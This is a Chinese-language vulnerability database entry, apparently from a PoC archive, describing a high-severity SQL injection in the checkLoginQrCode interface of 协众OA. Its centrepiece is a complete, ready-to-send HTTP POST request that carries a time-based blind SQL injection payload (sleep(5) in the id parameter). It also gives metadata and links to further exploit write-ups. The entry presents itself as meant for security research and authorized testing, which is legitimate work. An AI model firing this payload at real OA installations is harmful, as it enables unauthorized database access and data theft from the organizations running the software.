---
title: 协众OA checkLoginQrCode SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 协众OA
published: '2024-12-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/95fca53a-1d16-4bb8-8496-497a480c1fd7
biupoc_url: https://poc.biu.life/ti/lMXDfb9-cAmZ0vNGBcgvaIu__eOqPs0lzftPqBhnKclGfb065BSEHeY2TeZAz2zVgPYdCNw2fTlCiGDnmfhMdPOa
references:
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://www.ddpoc.com/DVB-2024-8585.html
- https://www.tutusec.com/1136.html
- https://blog.csdn.net/2202_75337448/article/details/144733516
- https://cn-sec.com/archives/tag/checkloginqrcode
- https://6cloudtech.com/portal/article/index/id/1471.html
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/39
---

# 协众OA checkLoginQrCode SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lMXDfb9-cAmZ0vNGBcgvaIu__eOqPs0lzftPqBhnKclGfb065BSEHeY2TeZAz2zVgPYdCNw2fTlCiGDnmfhMdPOa) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：协众OA
- **收录日期**：2024-12-16
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /index.php?app=main&func=common&action=commonJob&act=checkLoginQrCode HTTP/1.1
Host:
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Priority: u=0, i
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
 
id=(select * from (select sleep(5))z)
```

独立文件：[`pocs/2024/2024_协众oa-checkloginqrcode-sql注入漏洞.http`](../../pocs/2024/2024_协众oa-checkloginqrcode-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/95fca53a-1d16-4bb8-8496-497a480c1fd7
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://www.ddpoc.com/DVB-2024-8585.html
- https://www.tutusec.com/1136.html
- https://blog.csdn.net/2202_75337448/article/details/144733516
- https://cn-sec.com/archives/tag/checkloginqrcode
- https://6cloudtech.com/portal/article/index/id/1471.html
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/39
